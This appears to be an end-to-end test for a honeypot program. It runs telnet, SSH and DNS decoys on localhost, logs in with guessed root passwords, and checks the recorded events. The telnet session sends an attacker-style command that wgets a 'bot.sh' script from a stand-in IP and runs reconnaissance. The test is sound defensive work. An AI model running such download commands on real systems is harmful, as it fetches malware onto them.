"""Run the program with the remote access and DNS honeypots, as an operator would."""

import asyncio
import json
import os
import signal
import socket
import subprocess
import sys
from pathlib import Path

from honeypot.deception.remote.ssh._compat import asyncssh
from tests.end_to_end.test_run import honeypot, wait_until_healthy
from tests.helpers import free_port


async def telnet_session(port: int) -> bytes:
    reader, writer = await asyncio.open_connection("127.0.0.1", port)
    received = bytearray()

    async def until(marker: bytes) -> None:
        while marker not in received:
            chunk = await asyncio.wait_for(reader.read(4096), 10)
            assert chunk, f"connection closed before {marker!r}"
            received.extend(chunk)

    try:
        await until(b"login: ")
        writer.write(b"root\r\n")
        await until(b"Password: ")
        writer.write(b"admin123\r\n")
        await until(b"# ")
        writer.write(b"cd /tmp; wget http://203.0.113.9/bot.sh; uname -a\r\n")
        await until(b"/tmp# ")
        writer.write(b"exit\r\n")
        await writer.drain()
        await asyncio.wait_for(reader.read(), 10)
    finally:
        writer.close()
        await writer.wait_closed()
    return bytes(received)


async def ssh_session(port: int) -> str:
    async with asyncssh.connect(
        "127.0.0.1",
        port,
        known_hosts=None,
        client_keys=None,
        agent_path=None,
        config=None,
        username="root",
        password="toor",
    ) as connection:
        result = await connection.run("cat /etc/hostname; id -un", check=False)
    assert isinstance(result.stdout, str)
    return result.stdout


def dns_query(port: int) -> bytes:
    query = (
        b"\xab\xcd\x01\x00\x00\x01\x00\x00\x00\x00\x00\x00"
        b"\x03www\x07example\x03com\x00\x00\x01\x00\x01"
    )
    with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as client:
        client.settimeout(10)
        client.sendto(query, ("127.0.0.1", port))
        return client.recv(512)


def test_remote_access_and_dns(tmp_path: Path) -> None:
    telnet_port, ssh_port, dns_port = free_port(), free_port(), free_port(socket.SOCK_DGRAM)
    (tmp_path / "honeypot.yaml").write_text(
        "sensor:\n"
        "  id: e2e-remote\n"
        "health:\n"
        "  status_file: data/status.json\n"
        "telemetry:\n"
        "  sinks:\n"
        "    - {type: jsonl, path: data/events.jsonl}\n"
        "    - {type: sqlite, path: data/honeypot.db}\n"
        "honeypots:\n"
        "  - plugin: telnet\n"
        f"    listen: [{{host: 127.0.0.1, port: {telnet_port}}}]\n"
        "    settings: {failure_delay_seconds: 0}\n"
        "  - plugin: ssh\n"
        f"    listen: [{{host: 127.0.0.1, port: {ssh_port}}}]\n"
        "    settings: {host_key_types: [ed25519], host_key_directory: data/keys}\n"
        "  - plugin: dns\n"
        f"    listen: [{{host: 127.0.0.1, port: {dns_port}}}]\n"
    )
    validated = honeypot("config", "validate", "honeypot.yaml", cwd=tmp_path)
    assert validated.returncode == 0, validated.stderr

    process = subprocess.Popen(
        [sys.executable, "-m", "honeypot", "run", "--config", "honeypot.yaml"],
        cwd=tmp_path,
        env={**os.environ, "PYTHONUNBUFFERED": "1"},
        stdout=subprocess.PIPE,
        stderr=subprocess.PIPE,
        text=True,
    )
    try:
        wait_until_healthy(process, tmp_path)
        transcript = asyncio.run(telnet_session(telnet_port))
        assert b"Welcome to Ubuntu 20.04.6 LTS" in transcript
        assert b"Linux web01 5.4.0-169-generic" in transcript
        assert asyncio.run(ssh_session(ssh_port)) == "web01\nroot\n"
        answer = dns_query(dns_port)
        assert answer[:2] == b"\xab\xcd"
        assert answer.endswith(bytes([192, 0, 2, 10]))
    finally:
        process.send_signal(signal.SIGTERM)
        _, stderr = process.communicate(timeout=30)
    assert process.returncode == 0, stderr
    assert (tmp_path / "data/keys/ssh_host_ed25519_key").stat().st_mode & 0o777 == 0o600

    records = [
        json.loads(line) for line in (tmp_path / "data/events.jsonl").read_text().splitlines()
    ]
    commands = [
        (record["honeypot"], record["data"]["command"], record["tags"])
        for record in records
        if record["type"] == "command.executed"
    ]
    assert commands[0][:2] == ("telnet", "cd /tmp; wget http://203.0.113.9/bot.sh; uname -a")
    assert {"command:download", "command:recon"} <= set(commands[0][2])
    assert ("ssh", "cat /etc/hostname; id -un") in [command[:2] for command in commands]
    (query,) = [record for record in records if record["type"] == "query.received"]
    assert query["transport"] == "udp"
    assert query["data"]["name"] == "www.example.com."

    listed = honeypot(
        "events",
        "list",
        "--config",
        "honeypot.yaml",
        "--type",
        "authentication.attempt",
        cwd=tmp_path,
    )
    assert listed.returncode == 0, listed.stderr
    assert "username='root' password='admin123'" in listed.stdout
    assert "username='root' password='toor'" in listed.stdout
